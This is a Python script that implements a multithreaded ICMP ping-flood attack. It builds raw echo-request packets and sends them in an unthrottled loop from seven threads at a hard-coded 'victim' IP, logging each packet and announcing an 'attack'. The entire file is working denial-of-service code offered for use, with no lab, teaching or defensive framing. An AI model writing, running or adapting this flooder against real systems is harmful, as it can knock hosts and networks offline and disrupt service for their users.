import socket
import os
import struct
import time
import threading

NUM_THREADS = 7


def checksum(source):
    sum = 0
    count_to = (len(source) // 2) * 2
    count = 0
    while count < count_to:
        val = source[count + 1] * 256 + source[count]
        sum += val
        sum &= 0xffffffff
        count += 2
    if count_to < len(source):
        sum += source[-1]
        sum &= 0xffffffff
    sum = (sum >> 16) + (sum & 0xffff)
    sum += (sum >> 16)
    answer = ~sum & 0xffff
    return socket.htons(answer)


def create_icmp_packet(id, seq):
    header = struct.pack('!BBHHH', 8, 0, 0, id, seq)  # 8bytes
    payload = bytes(56)  # Optional payload size
    chksum = checksum(header + payload)
    header = struct.pack('!BBHHH', 8, 0, chksum, id, seq)
    return header + payload


def flood_worker(target_ip, thread_id):
    sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
    pid = (os.getpid() + thread_id) & 0xFFFF
    seq = 0
    print(f"[Thread {thread_id}] Started")
    try:
        while True:
            packet = create_icmp_packet(pid, seq)
            sock.sendto(packet, (target_ip, 1))
            seq = (seq + 1) % 65536
            print(f"[Thread {thread_id}] Sent packet {seq}")
            # time.sleep(0.001)
    except KeyboardInterrupt:
        print(f"[Thread {thread_id}] Stopped")


def ping_flood(target_ip):
    print(
        f"[+] Starting ICMP flood to {target_ip} with {NUM_THREADS} threads...")
    threads = []
    for i in range(NUM_THREADS):
        t = threading.Thread(target=flood_worker, args=(target_ip, i))
        t.daemon = True
        t.start()
        threads.append(t)
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("[!] Attack stopped by user.")


if __name__ == "__main__":
    victim = "192.168.68.101"  # Replace with target IP
    ping_flood(victim)
